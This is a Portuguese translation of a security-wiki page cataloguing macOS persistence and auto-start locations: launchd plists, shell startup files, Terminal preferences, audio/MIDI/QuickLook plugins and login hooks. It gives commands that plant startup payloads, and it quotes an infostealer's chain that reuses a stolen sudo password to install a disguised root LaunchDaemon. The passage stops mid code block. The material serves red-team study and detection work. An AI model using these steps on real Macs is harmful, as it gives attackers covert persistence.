# <span class="translation-source-anchor" id="macos-auto-start"></span>Inicialização automática do macOS

{{#include ../banners/hacktricks-training.md}}

Esta seção se baseia bastante na série de artigos [**Além dos bons e velhos LaunchAgents**](https://theevilbit.github.io/beyond/). Seu objetivo é identificar locais onde a gravação de um arquivo pode levar à execução posterior de código, o evento que dispara a execução e as permissões necessárias. A presença de um local não prova que o mecanismo está ativado. As verificações locais indicadas abaixo foram realizadas no macOS 26.5.2 (5 de outubro de 2026); elas não comprovam o comportamento em todas as versões do macOS.

> [!NOTE]
> “Disparado pela gravação” nem sempre significa “executado imediatamente após a gravação”. Alguns locais só são lidos no início da sessão, quando um aplicativo específico é iniciado ou quando o usuário realiza uma ação. Um payload gravável dentro de uma tarefa já configurada também é diferente da permissão para registrar uma nova tarefa. Faça testes em uma conta descartável ou em uma VM antes de confiar em uma técnica.

## <span class="translation-source-anchor" id="sandbox-bypass"></span>Contorno do sandbox

> [!TIP]
> Aqui você encontra locais de inicialização úteis para **contornar o sandbox** , que permitem executar algo simplesmente **gravando-o em um arquivo** e **aguardando** uma **ação** muito **comum**, um **período de tempo** determinado ou uma **ação que normalmente você pode realizar** de dentro de um sandbox, sem precisar de permissões de root.

### launchd

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations"></span>Locais

- **`/Library/LaunchAgents`**
  - **Disparador**: início da sessão do usuário (ou registro explícito)
  - Requer root
- **`/Library/LaunchDaemons`**
  - **Disparador**: inicialização do sistema (ou registro explícito)
  - Requer root
- **`/System/Library/LaunchAgents`**
  - **Disparador**: início da sessão do usuário; local do sistema Apple protegido
- **`/System/Library/LaunchDaemons`**
  - **Disparador**: inicialização do sistema; local do sistema Apple protegido
- **`~/Library/LaunchAgents`**
  - **Disparador**: novo início de sessão

Não existe um local `~/Library/LaunchDaemons` verificado pelo `launchd`. As tarefas por usuário devem ficar em `~/Library/LaunchAgents`; o diretório de daemons do sistema é `/Library/LaunchDaemons`. O [guia de inicialização do launchd da Apple](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html) documenta os locais verificados.

> [!TIP]
> Como curiosidade, **`launchd`** tem uma lista de propriedades incorporada numa seção Mach-O chamada `__Text.__config`, que contém outros serviços conhecidos que o launchd precisa iniciar. Além disso, esses serviços podem conter `RequireSuccess`, `RequireRun` e `RebootOnSuccess`, que indicam que precisam ser executados e concluídos com sucesso.
>
> É claro que não pode ser modificado devido à assinatura de código.

#### <span class="translation-source-anchor" id="description--exploitation"></span>Descrição e exploração

**`launchd`** é o **primeiro** **processo** executado pelo kernel do OS X na inicialização e o último a terminar no desligamento. Ele deve sempre ter o **PID 1**. Esse processo **lê e executa** as configurações indicadas nas **listas de propriedades** **ASEP** em:

- `/Library/LaunchAgents`: agentes por usuário instalados pelo administrador
- `/Library/LaunchDaemons`: daemons de todo o sistema instalados pelo administrador
- `/System/Library/LaunchAgents`: agentes por usuário fornecidos pela Apple.
- `/System/Library/LaunchDaemons`: daemons de todo o sistema fornecidos pela Apple.

Quando um usuário inicia sessão, `launchd` carrega as listas de propriedades em `~/Library/LaunchAgents` desse usuário com as permissões dele. Os trabalhos são iniciados conforme suas chaves; carregar uma lista de propriedades não implica que o processo seja executado imediatamente.

A **principal diferença entre agentes e daemons é que os agentes são carregados quando o usuário inicia sessão, e os daemons são carregados na inicialização do sistema** (pois há serviços, como o SSH, que precisam ser executados antes que qualquer usuário acesse o sistema). Além disso, os agentes podem usar a interface gráfica, enquanto os daemons precisam ser executados em segundo plano.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
        <string>com.apple.someidentifier</string>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>touch /tmp/launched</string>
    </array>
    <key>RunAtLoad</key><true/> <!--Execute at system startup-->
    <key>StartInterval</key>
    <integer>800</integer> <!--Execute each 800s-->
    <key>KeepAlive</key>
    <dict>
        <key>SuccessfulExit</key><false/> <!--Re-execute if exit unsuccessful-->
        <!--If previous is true, then re-execute in successful exit-->
    </dict>
</dict>
</plist>
```

Cada elemento de `ProgramArguments` é um argumento separado; `launchd` não interpreta uma única string como um comando do shell. O exemplo corrigido acima pode ser verificado quanto à sintaxe sem ser carregado, usando `plutil -lint /path/to/example.plist`. Consulte a página local do manual `man launchd.plist` para obter informações sobre `ProgramArguments`, `RunAtLoad` e `KeepAlive`.

#### <span class="translation-source-anchor" id="file-event-triggers-in-existing-jobs"></span>Gatilhos de eventos de arquivo em trabalhos existentes

Um agente ou daemon **já carregado** pode usar `WatchPaths` para iniciar quando um caminho especificado for alterado. `QueueDirectories` inicia um trabalho enquanto um diretório não está vazio; `StartOnMount` inicia quando um volume é montado. O [guia da Apple sobre launchd](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html#//apple_ref/doc/uid/10000172i-CH2-SW9) inclui exemplos de `WatchPaths` e `QueueDirectories`. Uma gravação em um arquivo monitorado aciona o **trabalho já configurado**; ela só permite a execução de código arbitrário se quem grava também puder controlar o executável, o script ou os dados interpretados pelo trabalho. Escrever uma nova lista de propriedades fora de um local monitorado ou registrado não faz com que ela seja carregada.

Esta prova de conceito com limpeza automática registra um **agente temporário de usuário** com um nome exclusivo, altera apenas o próprio arquivo monitorado e remove o agente. Foi executada com sucesso no macOS 26.5.2, sem encerrar a sessão ou reiniciar o sistema:

```python
import os, pathlib, plistlib, subprocess, tempfile, time, uuid

label = f"org.hacktricks.watchtest.{uuid.uuid4().hex}"
target = f"gui/{os.getuid()}"
with tempfile.TemporaryDirectory(prefix="ht-watch-") as root:
    base = pathlib.Path(root)
    watched, marker, plist = base / "watched", base / "ran", base / "agent.plist"
    watched.write_text("before\n")
    plist.write_bytes(plistlib.dumps({
        "Label": label,
        "ProgramArguments": ["/usr/bin/touch", str(marker)],
        "WatchPaths": [str(watched)],
        "RunAtLoad": False,
    }))
    subprocess.run(["launchctl", "bootstrap", target, str(plist)], check=True)
    try:
        marker.unlink(missing_ok=True)
        watched.write_text("after\n")
        for _ in range(30):
            if marker.exists():
                break
            time.sleep(0.1)
        print("watch fired:", marker.exists())
    finally:
        subprocess.run(["launchctl", "bootout", f"{target}/{label}"], check=True)
```

A execução local exibiu `watch fired: True`, e `bootout` foi concluído com sucesso. `launchctl bootstrap` é usado aqui apenas dentro da prova de conceito isolada; **não** é necessário para um trabalho que já esteja carregado. Para avaliar com segurança um trabalho existente, leia sua lista de propriedades e o caminho resolvido de `ProgramArguments`; em seguida, verifique se o executável relevante ou o arquivo interpretado pode ser gravado, sem alterá-lo.

Há casos em que um **agente precisa ser executado antes que o usuário inicie sessão**; esses agentes são chamados de **PreLoginAgents**. Por exemplo, isto é útil para fornecer tecnologia assistiva no início de sessão. Também podem ser encontrados em `/Library/LaunchAgents`(veja [**aqui**](https://github.com/HelmutJ/CocoaSampleCode/tree/master/PreLoginAgents) um exemplo).

> [!TIP]
> Os novos arquivos de configuração de Daemons ou Agents serão **carregados após a próxima reinicialização ou usando** `launchctl load <target.plist>` Também é **possível carregar arquivos .plist sem essa extensão** com `launchctl -F <file>` (porém, esses arquivos plist não serão carregados automaticamente após a reinicialização).\
> Também é possível **descarregar** com `launchctl unload <target.plist>` (o processo apontado por ele será encerrado),
>
> Para **garantir** que não haja **nada** (como uma substituição) **impedindo** um **Agent** ou **Daemon** **de** **ser executado**, execute: `sudo launchctl load -w /System/Library/LaunchDaemons/com.apple.smdb.plist`

Listar todos os agents e daemons carregados pelo usuário atual:

```bash
launchctl list
```

#### <span class="translation-source-anchor" id="example-malicious-launchdaemon-chain-password-reuse"></span>Exemplo de cadeia maliciosa de LaunchDaemon (reutilização de senha)

Um infostealer recente para macOS reutilizou uma **senha sudo capturada** para instalar um agent de usuário e um LaunchDaemon de root:<sup>[[1]](#references)</sup>

- Grave o loop do agent em `~/.agent` e torne-o executável.
- Gere um plist em `/tmp/starter` apontando para esse agent.
- Reutilize a senha roubada com `sudo -S` para copiá-lo para `/Library/LaunchDaemons/com.finder.helper.plist`, definir `root:wheel` e carregá-lo com `launchctl load`.
- Inicie o agent silenciosamente por meio de `nohup ~/.agent >/dev/null 2>&1 &` para desanexar a saída.

```bash
printf '%s\n' "$pw" | sudo -S cp /tmp/starter /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S chown root:wheel /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S launchctl load /Library/LaunchDaemons/com.finder.helper.plist
nohup "$HOME/.agent" >/dev/null 2>&1 &
```
> [!WARNING]
> Um plist de daemon colocado em `/Library/LaunchDaemons` não se torna seguro por receber a propriedade de um usuário. O `launchd` exige propriedade e permissões apropriadas para tarefas do sistema e pode rejeitar um plist inseguro. Um daemon pertencente ao root normalmente é executado como root, a menos que sua configuração selecione outra conta. Verifique `UserName`, `GroupName`, a propriedade e os diagnósticos do `launchctl` da tarefa; não deduza a identidade de execução apenas pelo nome do proprietário do plist.

#### <span class="translation-source-anchor" id="more-info-about-launchd"></span>Mais informações sobre launchd

**`launchd`** é o **primeiro** processo em modo de usuário iniciado pelo **kernel**. A inicialização do processo deve ser **bem-sucedida** e ele **não pode encerrar nem falhar**. Ele é até mesmo **protegido** contra alguns **sinais de encerramento**.

Uma das primeiras coisas que o `launchd` faria seria **iniciar** todos os **daemons** , como:

- **Daemons de temporizador** baseados no horário de execução:
  - `com.apple.atrun.plist` invoca `/usr/libexec/atrun` com `StartInterval = 30` segundos no macOS 26.5.2; seu estado efetivo de ativação pode diferir da chave `Disabled` do plist porque o launchd mantém as substituições separadamente.
  - `com.vix.cron.plist` invoca `/usr/sbin/cron` enquanto `/usr/lib/cron/tabs` contém tarefas. `com.apple.systemstats.daily` é um serviço agendado diferente, não o daemon cron.
- **Daemons de rede** como:
  - `org.cups.cups-lpd`: Escuta em TCP (`SockType: stream`) com `SockServiceName: printer`
    - SockServiceName deve ser uma porta ou um serviço de `/etc/services`
  - `com.apple.xscertd.plist`: Escuta em TCP na porta 1640
- **Daemons de caminho** executados quando um caminho especificado é alterado:
  - `com.apple.postfix.master`: Verifica o caminho `/etc/postfix/aliases`
- **Daemons de notificações do IOKit**:
  - `com.apple.xartstorageremoted`: `"com.apple.iokit.matching" => { "com.apple.device-attach" => { "IOMatchLaunchStream" => 1 ...`
- **Porta Mach:**
  - `com.apple.xscertd-helper.plist`: A entrada `MachServices` indica o nome `com.apple.xscertd.helper`
- **Agente de eventos do usuário:**
  - Isso é diferente do anterior. Ele faz com que o launchd inicie aplicativos em resposta a um evento específico. No entanto, neste caso, o binário principal envolvido não é o `launchd`, mas sim `/usr/libexec/UserEventAgent`. Ele carrega plug-ins da pasta restrita pelo SIP /System/Library/UserEventPlugins/, onde cada plug-in indica seu inicializador na chave `XPCEventModuleInitializer` ou, no caso de plug-ins mais antigos, no dicionário `CFPluginFactories`, sob a chave `FB86416D-6164-2070-726F-70735C216EC0` do arquivo `Info.plist`.

### <span class="translation-source-anchor" id="shell-startup-files"></span>arquivos de inicialização do shell

Descrição: [https://theevilbit.github.io/beyond/beyond_0001/](https://theevilbit.github.io/beyond/beyond_0001/)<sup>[[2]](#references)</sup>\
Descrição (xterm): [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
- Contorno do TCC: [✅](https://emojipedia.org/check-mark-button)
  - Mas é preciso encontrar um aplicativo com um contorno do TCC que execute um shell que carregue esses arquivos

#### <span class="translation-source-anchor" id="locations-1"></span>Locais

- **`~/.zshenv`** (ou uma versão compilada mais recente **`~/.zshenv.zwc`**)
  - **Acionamento**: Qualquer execução comum do zsh, incluindo uma execução não interativa com `zsh -c`; `zsh -f` ignora os arquivos de inicialização do usuário.
- **`~/.zshrc`**
  - **Acionamento**: O zsh interativo é iniciado.
- **`~/.zprofile`, `~/.zlogin`**
  - **Acionador**: O zsh de login é iniciado; estes arquivos são lidos antes e depois de `.zshrc`, respectivamente.
- **`/etc/zshenv`, `/etc/zprofile`, `/etc/zshrc`, `/etc/zlogin`**
  - **Acionador**: Abrir um terminal com zsh
  - Requer root
- **`~/.zlogout`**
  - **Acionador**: Um zsh de login é encerrado normalmente; não se aplica à saída de qualquer terminal ou shell.
- **`/etc/zlogout`**
  - **Acionador**: Sair de um terminal com zsh
  - Requer root
- Possivelmente mais informações em: **`man zsh`**
- **`~/.bashrc`**
  - **Acionador**: Iniciar o Bash interativo **sem login** . Um Bash interativo de login só lê esse arquivo se um arquivo de login o incluir explicitamente.
- **`~/.bash_profile`, `~/.bash_login`, `~/.profile`**
  - **Acionador**: Iniciar o Bash de login; o primeiro arquivo legível nessa ordem é executado. `~/.profile` é ignorado se qualquer um dos arquivos anteriores existir.
- **`/etc/profile`**
  - **Acionador**: Iniciar o Bash de login; alterá-lo requer root.
- **`~/.tcshrc`** ou, se estiver ausente, **`~/.cshrc`**
  - **Acionador**: Iniciar `tcsh`, inclusive um `tcsh -c` não interativo neste Mac. O usuário precisa invocar de fato o `tcsh`; ele não é o shell padrão do macOS.
- **`~/.login`**
  - **Acionador**: Iniciar um `tcsh` de login após o arquivo rc.
- `~/.xinitrc`, `~/.xserverrc`, `/opt/X11/etc/X11/xinit/xinitrc.d/`
  - **Acionador**: Esperava-se que fosse acionado com o xterm, mas ele **não está instalado** e, mesmo após a instalação, este erro é exibido: xterm: `DISPLAY is not set`<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="description--exploitation-1"></span>Descrição e exploração

Ao iniciar um ambiente de shell como `zsh` ou `bash`, **determinados arquivos de inicialização são executados**. Atualmente, o macOS usa `/bin/zsh` como shell padrão. O fato de o Terminal ou o SSH iniciar um shell de login ou interativo depende da configuração; não presuma que todos os arquivos acima sejam executados em cada sessão. Embora `bash` e `sh` também estejam presentes no macOS, é necessário invocá-los explicitamente para usá-los.<sup>[[2]](#references)</sup> A [referência dos arquivos de inicialização do zsh](https://zsh.sourceforge.io/Doc/Release/Files.html) especifica a ordem, a substituição por `ZDOTDIR` e a regra de `.zwc`.

O experimento somente de leitura a seguir usou um `ZDOTDIR` descartável no macOS 26.5.2. Ele mostra quais arquivos do usuário foram lidos; nenhum arquivo real de inicialização do shell foi alterado:

```bash
lab=$(mktemp -d)
for name in zshenv zprofile zshrc zlogin zlogout; do
  printf 'print -r -- %s >> "$ZDOTDIR/seen"\n' "$name" > "$lab/.$name"
done
for flags in -c -ic -lc -lic; do
  : > "$lab/seen"
  ZDOTDIR="$lab" /bin/zsh "$flags" ':'
  printf '%s: %s\n' "$flags" "$(tr '\n' ' ' < "$lab/seen")"
done
rm -r "$lab"
```

A ordem observada foi `-c`: `zshenv`; `-ic`: `zshenv zshrc`; `-lc`: `zshenv zprofile zlogin`; `-lic`: `zshenv zprofile zshrc zlogin zlogout`. `ZDOTDIR` precisa apontar para o diretório alternativo; apenas criar arquivos em um diretório arbitrário não é suficiente.

A [referência de inicialização do Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html) diferencia os shells de login dos interativos. Na máquina de teste com macOS 26.5.2, um `HOME` isolado contendo os quatro arquivos de inicialização do usuário produziu: `bash -c` → nenhum; `bash -ic` → `.bashrc`; `bash -lc` e `bash -lic` → somente `.bash_profile`. A remoção de `.bash_profile` fez o Bash de login ler `.bash_login` e, depois, `.profile`, quando este também foi removido. `BASH_ENV` pode direcionar o Bash não interativo a um arquivo, mas essa variável de ambiente já precisa estar definida no processo que o invoca. Um `exit` explícito no Bash de login também pode carregar `~/.bash_logout`.

O manual local `tcsh(1)` documenta sua ordem de inicialização separada. Com um `HOME` descartável, `/bin/tcsh -c :` leu `.tcshrc`, ou `.cshrc` quando `.tcshrc` não existia. Um `tcsh` de login descartável leu `.tcshrc` e `.login`. Essas verificações criaram e removeram apenas arquivos temporários.

### <span class="translation-source-anchor" id="re-opened-applications"></span>Aplicativos reabertos

> [!CAUTION]
> Configurar a exploração indicada e sair da sessão e entrar novamente, ou até mesmo reiniciar, não executou o aplicativo durante os testes. Talvez seja necessário que o aplicativo esteja em execução quando essas ações forem realizadas.

**Relato**: [https://theevilbit.github.io/beyond/beyond_0021/](https://theevilbit.github.io/beyond/beyond_0021/)<sup>[[4]](#references)</sup>

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location"></span>Localização

- **`~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`**
  - **Acionador**: Reiniciar, reabrindo os aplicativos

#### <span class="translation-source-anchor" id="description--exploitation-2"></span>Descrição e exploração

Todos os aplicativos a serem reabertos ficam dentro do plist `~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`<sup>[[4]](#references)</sup>

Então, para fazer com que os aplicativos reabertos iniciem o seu, basta **adicionar seu aplicativo à lista**.

O UUID pode ser encontrado listando esse diretório ou com `ioreg -rd1 -c IOPlatformExpertDevice | awk -F'"' '/IOPlatformUUID/{print $4}'`

Para verificar quais aplicativos serão reabertos, você pode executar:

```bash
defaults -currentHost read com.apple.loginwindow TALAppsToRelaunchAtLogin
#or
plutil -p ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

Para **adicionar um aplicativo a esta lista** , você pode usar:

```bash
# Adding iTerm2
/usr/libexec/PlistBuddy -c "Add :TALAppsToRelaunchAtLogin: dict" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BackgroundState 2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BundleID com.googlecode.iterm2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Hide 0" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Path /Applications/iTerm.app" \
    ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

### <span class="translation-source-anchor" id="terminal-preferences"></span>Preferências do Terminal

Relato: [https://theevilbit.github.io/beyond/beyond_0020/](https://theevilbit.github.io/beyond/beyond_0020/)<sup>[[5]](#references)</sup>

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
- Contorno do TCC: [✅](https://emojipedia.org/check-mark-button)
  - O Terminal usa as permissões FDA do usuário que o utiliza

#### <span class="translation-source-anchor" id="location-1"></span>Localização

- **`~/Library/Preferences/com.apple.Terminal.plist`**
  - **Acionador**: Abrir uma nova janela ou aba do Terminal usando o perfil cujas configurações do Shell contêm o comando de inicialização

#### <span class="translation-source-anchor" id="description--exploitation-3"></span>Descrição e exploração

Em **`~/Library/Preferences`** são armazenadas as preferências do usuário nos Aplicativos. Algumas dessas preferências podem conter uma configuração para **executar outros aplicativos/scripts**.<sup>[[5]](#references)</sup>

Por exemplo, o Terminal pode executar um comando na inicialização:

<figure><img src="../images/image (1148).png" alt="" width="495"><figcaption></figcaption></figure>

Essa configuração é refletida no arquivo **`~/Library/Preferences/com.apple.Terminal.plist`** desta forma:

```bash
[...]
"Window Settings" => {
    "Basic" => {
      "CommandString" => "touch /tmp/terminal_pwn"
      "Font" => {length = 267, bytes = 0x62706c69 73743030 d4010203 04050607 ... 00000000 000000cf }
      "FontAntialias" => 1
      "FontWidthSpacing" => 1.004032258064516
      "name" => "Basic"
      "ProfileCurrentVersion" => 2.07
      "RunCommandAsShell" => 0
      "type" => "Window Settings"
    }
[...]
```

Se o perfil relevante contiver um comando de inicialização e o Terminal ler essa preferência, uma nova sessão usando esse perfil poderá executá-lo. [O guia atual do Terminal da Apple](https://support.apple.com/guide/terminal/trmlshll/mac) documenta o comando **Shell → Startup** por perfil. Abrir o Terminal sem iniciar uma nova sessão usando esse perfil não é suficiente. As edições de preferências abaixo **não** foram executadas no Mac de pesquisa.

Você pode adicionar isso pela linha de comando com:

```bash
# Add
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" 'touch /tmp/terminal-start-command'" $HOME/Library/Preferences/com.apple.Terminal.plist
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"RunCommandAsShell\" 0" $HOME/Library/Preferences/com.apple.Terminal.plist

# Remove
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" ''" $HOME/Library/Preferences/com.apple.Terminal.plist
```

### <span class="translation-source-anchor" id="terminal-scripts--other-file-extensions"></span>Scripts do Terminal / Outras extensões de arquivo

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
- Contorno do TCC: [✅](https://emojipedia.org/check-mark-button)
  - O Terminal pode usar as permissões de Acesso Total ao Disco do usuário que o utiliza

#### <span class="translation-source-anchor" id="location-2"></span>Localização

- **Qualquer lugar**
  - **Gatilho**: abrir o arquivo específico `.terminal`, `.command` ou `.tool`

#### <span class="translation-source-anchor" id="description--exploitation-4"></span>Descrição e exploração

Se um usuário abrir um arquivo de configurações **`.terminal`** , o Terminal poderá criar uma sessão a partir do perfil; arquivos executáveis **`.command`** e **`.tool`** também podem ser abertos no Terminal. Este é um gatilho explícito de abertura de arquivo, não uma execução provocada simplesmente por abrir o Terminal. Qualquer acesso TCC herdado depende das permissões efetivamente concedidas ao Terminal e da operação tentada. O exemplo histórico abaixo não foi executado no Mac de pesquisa.

Experimente com:

```bash
# Prepare the payload
cat > /tmp/test.terminal << EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>CommandString</key>
	<string>/usr/bin/touch /tmp/ht-terminal-file-marker</string>
	<key>ProfileCurrentVersion</key>
	<real>2.0600000000000001</real>
	<key>RunCommandAsShell</key>
	<false/>
	<key>name</key>
	<string>exploit</string>
	<key>type</key>
	<string>Window Settings</string>
</dict>
</plist>
EOF

# Trigger it
open /tmp/test.terminal

# After inspecting the marker, remove the disposable file and marker:
rm -f /tmp/test.terminal /tmp/ht-terminal-file-marker
```

Você também pode usar as extensões **`.command`** e **`.tool`**, com conteúdo de scripts de shell comuns; eles também serão abertos pelo Terminal.

> [!CAUTION]
> Se o Terminal tiver **Acesso Total ao Disco** , poderá concluir essa ação (observe que o comando executado ficará visível em uma janela do Terminal).

### <span class="translation-source-anchor" id="audio-plugins"></span>Plug-ins de áudio

Relato: [https://theevilbit.github.io/beyond/beyond_0013/](https://theevilbit.github.io/beyond/beyond_0013/)<sup>[[6]](#references)</sup>\
Relatório: [https://posts.specterops.io/audio-unit-plug-ins-896d3434a882](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)<sup>[[7]](#references)</sup>

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
- Contorno do TCC: [🟠](https://emojipedia.org/large-orange-circle)
  - Talvez você consiga acesso adicional ao TCC

#### <span class="translation-source-anchor" id="location-3"></span>Localização

- **`/Library/Audio/Plug-Ins/HAL`**
  - Requer acesso root
  - **Acionamento**: o servidor Core Audio carrega um plug-in de dispositivo HAL compatível; uma reinicialização do servidor pode fazer com que ele seja detectado novamente
- **`/Library/Audio/Plug-ins/Components`**
  - Requer acesso root
  - **Acionamento**: um host de áudio detecta e instancia o Audio Unit instalado
- **`~/Library/Audio/Plug-ins/Components`**
  - **Acionamento**: um host de áudio detecta e instancia o Audio Unit instalado
- **`/System/Library/Components`**
  - Local protegido pelo sistema e fornecido pela Apple
  - **Acionamento**: um host de áudio instancia um componente do sistema correspondente

#### <span class="translation-source-anchor" id="description"></span>Descrição

De acordo com os relatórios anteriores, é possível **compilar alguns plug-ins de áudio** e fazer com que sejam carregados.<sup>[[6]](#references)[[7]](#references)</sup>

Os plug-ins de dispositivo HAL e os Audio Units usam caminhos de carregamento distintos. [O guia de hospedagem de Audio Units da Apple](https://developer.apple.com/library/archive/documentation/MusicAudio/Conceptual/CoreAudioOverview/ARoadmaptoCommonTasks/ARoadmaptoCommonTasks.html) diz que um host precisa localizar e instanciar um componente; copiá-lo para um diretório de varredura ou reiniciar `coreaudiod` não comprova, por si só, que ele foi executado. Os plug-ins AUv2 são executados no processo do host, enquanto [as orientações atuais da Apple para Audio Units](https://developer.apple.com/documentation/audiotoolbox/incorporating-audio-effects-and-instruments) dizem que, no macOS, o AUv3 é executado em um processo separado por padrão. As restrições de assinatura, sandbox e validação de bibliotecas dependem do host. Nenhum plug-in de áudio foi instalado ou executado no Mac de pesquisa.

### <span class="translation-source-anchor" id="coremidi-drivers-midiserver"></span>Drivers CoreMIDI (MIDIServer)

Relatório: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Seu código é executado dentro do processo `MIDIServer`, não no sandbox do seu app
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)
  - `MIDIServer` é executado no seu próprio perfil de sandbox `seatbelt`

#### <span class="translation-source-anchor" id="location-4"></span>Localização

- **`~/Library/Audio/MIDI Drivers/*.plugin`**
  - Não requer root (gravável pelo usuário)
  - **Gatilho**: `MIDIServer` inicia (ou reinicia). Ele é iniciado sob demanda na primeira vez que qualquer processo usa CoreMIDI (abrindo o *Configuração de Áudio e MIDI*, GarageBand, um DAW ou uma página que usa WebMIDI)
- **`/Library/Audio/MIDI Drivers/*.plugin`**
  - Requer root
  - **Gatilho**: o mesmo que acima

#### <span class="translation-source-anchor" id="description--exploitation-5"></span>Descrição e exploração

O `MIDIServer` da Apple (`/System/Library/Frameworks/CoreMIDI.framework/MIDIServer`) carrega pacotes de **driver** MIDI dos diretórios `Audio/MIDI Drivers`. O binário é assinado pela Apple, mas vem com a entitlement `com.apple.security.cs.disable-library-validation`, então carregará um pacote **não assinado ou assinado ad hoc por uma equipe diferente**, permitindo a execução de código dentro de um processo separado, pertencente à Apple **sem root**.<sup>[[53]](#references)</sup>

Verificado no macOS 26 (somente leitura):

```bash
# user-writable, no root needed
ls -ld ~/Library/"Audio/MIDI Drivers"            # exists, owned by the user
codesign -d --entitlements :- /System/Library/Frameworks/CoreMIDI.framework/MIDIServer 2>/dev/null \
  | grep disable-library-validation              # -> com.apple.security.cs.disable-library-validation
```

Um driver é um pacote padrão que exporta uma fábrica `MIDIDriverInterface`; colocar o payload na fábrica/construtor faz com que ele seja executado assim que o `MIDIServer` enumera os drivers. Compile-o, coloque-o em `~/Library/Audio/MIDI Drivers/Evil.plugin` e, em seguida, acione o carregamento sem encerrar a sessão nem reiniciar:

```bash
# starts MIDIServer, which scans the driver directories
open -a "Audio MIDI Setup"
```

### <span class="translation-source-anchor" id="quicklook-plugins"></span>Plugins do QuickLook

Artigo: [https://theevilbit.github.io/beyond/beyond_0012/](https://theevilbit.github.io/beyond/beyond_0012/)<sup>[[8]](#references)</sup>

- Útil para escapar do sandbox: [✅](https://emojipedia.org/check-mark-button)
- Bypass do TCC: [🟠](https://emojipedia.org/large-orange-circle)
  - Você pode obter acesso adicional ao TCC

#### <span class="translation-source-anchor" id="location-5"></span>Localização

- `/System/Library/QuickLook`
- `/Library/QuickLook`
- `~/Library/QuickLook`
- `/Applications/AppNameHere/Contents/Library/QuickLook/`
- `~/Applications/AppNameHere/Contents/Library/QuickLook/`

#### <span class="translation-source-anchor" id="description--exploitation-6"></span>Descrição e exploração

Os plugins do QuickLook podem ser executados quando você **aciona a pré-visualização de um arquivo** (pressione a barra de espaço com o arquivo selecionado no Finder) e há um **plugin compatível com esse tipo de arquivo** instalado.<sup>[[8]](#references)</sup>

É possível compilar seu próprio plugin do QuickLook, colocá-lo em um dos locais anteriores para carregá-lo e, em seguida, acessar um arquivo compatível e pressionar a barra de espaço para acioná-lo.

Esses caminhos se referem a pacotes legados `.qlgenerator`; o [guia de arquitetura do Quick Look da Apple](https://developer.apple.com/library/archive/documentation/UserExperience/Conceptual/Quicklook_Programming_Guide/Articles/QLArchitecture.html) documenta a ordem de busca e os tipos de arquivo correspondentes. As **extensões de app** atuais do Quick Look são empacotadas com um app e têm regras diferentes de registro e execução. A presença de um gerador não comprova que ele vence a seleção de tipo nem que seu código seja executado no próprio Finder. O caminho legado do gerador foi analisado com base na documentação e na presença do diretório; nenhum gerador foi instalado ou carregado no Mac usado na pesquisa.

### <span class="translation-source-anchor" id="loginlogout-hooks"></span>~~Ganchos de início/fim de sessão~~

> [!CAUTION]
> Isso não funcionou para mim, nem com o LoginHook do usuário nem com o LogoutHook do root

**Análise**: [https://theevilbit.github.io/beyond/beyond_0022/](https://theevilbit.github.io/beyond/beyond_0022/)<sup>[[9]](#references)</sup>

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-6"></span>Localização

- É preciso conseguir executar algo como `defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh`
  - `Lo`calizado em `~/Library/Preferences/com.apple.loginwindow.plist`

Eles estão obsoletos, mas podem ser usados para executar comandos quando um usuário inicia sessão.<sup>[[9]](#references)</sup>

```bash
cat > $HOME/hook.sh << EOF
#!/bin/bash
echo 'My is: \`id\`' > /tmp/login_id.txt
EOF
chmod +x $HOME/hook.sh
defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh
